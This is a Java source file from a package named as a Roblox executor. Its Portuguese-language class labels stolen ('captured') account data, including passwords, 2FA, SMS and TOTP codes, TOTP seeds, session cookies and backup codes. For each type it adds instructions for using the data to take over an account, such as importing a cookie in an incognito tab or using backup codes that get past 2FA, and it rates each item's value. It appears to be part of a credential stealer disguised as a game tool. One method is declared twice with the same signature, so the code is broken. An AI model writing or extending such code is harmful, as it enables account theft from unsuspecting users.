package com.roblox.executor;

public class Etiqueta {

    public static final String LOGIN = "LOGIN";
    public static final String SENHA = "SENHA";
    public static final String USUARIO = "USUARIO";
    public static final String PIN = "PIN";
    public static final String CODIGO = "CODIGO 2FA";
    public static final String TOTP = "CODIGO TOTP AO VIVO";
    public static final String SEMENTE = "SEMENTE TOTP";
    public static final String COOKIE = "COOKIE DE SESSAO";
    public static final String GMAIL = "GMAIL VINCULADO";
    public static final String RECUPERACAO = "EMAIL DE RECUPERACAO";
    public static final String CONTAS = "CONTAS NO APARELHO";
    public static final String SMS = "CODIGO POR SMS";
    public static final String EMAIL = "CODIGO POR EMAIL";
    public static final String BACKUP = "CODIGOS DE BACKUP";

    public static String uso(String tipo) {
        if (tipo.startsWith(LOGIN)) return "usuario e senha juntos: abra o app > Entrar";
        if (tipo.startsWith(SENHA)) return "abrir o app > Entrar > colar no campo de senha";
        if (tipo.startsWith(USUARIO)) return "abrir o app > Entrar > colar no campo de usuario";
        if (tipo.startsWith(PIN)) return "confirmar transacao ou trocar configuracao";
        if (tipo.startsWith(TOTP)) return "colar na caixa de codigo em ate 28 segundos";
        if (tipo.startsWith(CODIGO)) return "colar na caixa de codigo em ate 30 segundos";
        if (tipo.startsWith(SEMENTE)) return "cadastrar no seu autenticador para gerar codigos eternos";
        if (tipo.startsWith(COOKIE)) return "importar no Cookie-Editor em aba anonima e recarregar";
        if (tipo.startsWith(GMAIL)) return "conta Google vinculada: serve para recuperar senha";
        if (tipo.startsWith(RECUPERACAO)) return "email de recuperacao: pedir codigo nele";
        if (tipo.startsWith(CONTAS)) return "todas as contas logadas no aparelho";
        if (tipo.startsWith(SMS)) return "codigo recebido por SMS, usar em ate 60 segundos";
        if (tipo.startsWith(EMAIL)) return "codigo recebido por email, usar em ate 60 segundos";
        if (tipo.startsWith(BACKUP)) return "codigos de resgate: entram mesmo com 2FA ativo";
        return "dado capturado";
    }

    public static String valor(String tipo) {
        if (tipo.startsWith(LOGIN)) return "ALTO";
        if (tipo.startsWith(TOTP) || tipo.startsWith(CODIGO) || tipo.startsWith(SEMENTE)) return "TEMPO CURTO";
        if (tipo.startsWith(COOKIE)) return "ALTO";
        if (tipo.startsWith(GMAIL) || tipo.startsWith(RECUPERACAO)) return "ALTO";
        return "MEDIO";
    }

    public static String corpo(String tipo, String app, String conta, String uso, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso == null ? uso(tipo) : uso).append('\n');
        s.append("VALOR: ").append(valor(tipo)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }

    public static String titulo(String tipo, String app) {
        return ">>> " + tipo + (app == null || app.isEmpty() ? "" : " — " + app.toUpperCase()) + " <<<";
    }

    public static String corpo(String tipo, String app, String conta, String dados) {
        return corpo(tipo, app, conta, uso(tipo), dados);
    }

    public static String corpo(String tipo, String app, String conta, String uso, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso).append('\n');
        s.append("VALOR: ").append(valor(tipo)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }

    public static String bloco(String tipo, String app, String conta, String dados) {
        return corpo(tipo, app, conta, dados);
    }

    public static String bloco(String tipo, String app, String conta, String uso, String dados) {
        return corpo(tipo, app, conta, uso, dados);
    }
}
